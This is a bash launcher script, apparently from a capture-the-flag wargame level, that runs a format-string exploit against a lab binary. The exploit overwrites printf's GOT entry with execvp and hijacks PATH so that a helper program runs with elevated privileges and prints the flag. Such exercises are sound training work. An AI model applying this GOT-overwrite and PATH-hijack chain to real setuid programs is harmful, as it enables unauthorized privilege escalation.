#!/bin/bash
# rainfall level04 - riviera exploit launcher (execvp strategy)
#
# 1. setup.py compiles a helper ELF whose filename IS the format string, into
#    /home/level04, so execvp can find it on PATH.
# 2. exploit.py emits the format string (Tag) + target addresses (Message).
# 3. We run riviera with PATH=/home/level04 so that, after printf's GOT is
#    overwritten with execvp, flush_log's printf(tag) -> execvp(tag,argv) finds
#    and runs the helper as flag04, which prints the flag.
#
#     sh launch.sh

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
SETUP="${SCRIPT_DIR}/setup.py"
EXPLOIT="${SCRIPT_DIR}/exploit.py"
TARGET="/home/level04/riviera"
HELPER_DIR="/home/level04"

# Build the helper (its name is the format string).
python3 "${SETUP}" || { echo "[-] setup failed"; exit 1; }

# Fire: PATH must put /home/level04 first so execvp finds the helper by name.
python3 "${EXPLOIT}" | PATH="${HELPER_DIR}:${PATH}" "${TARGET}"
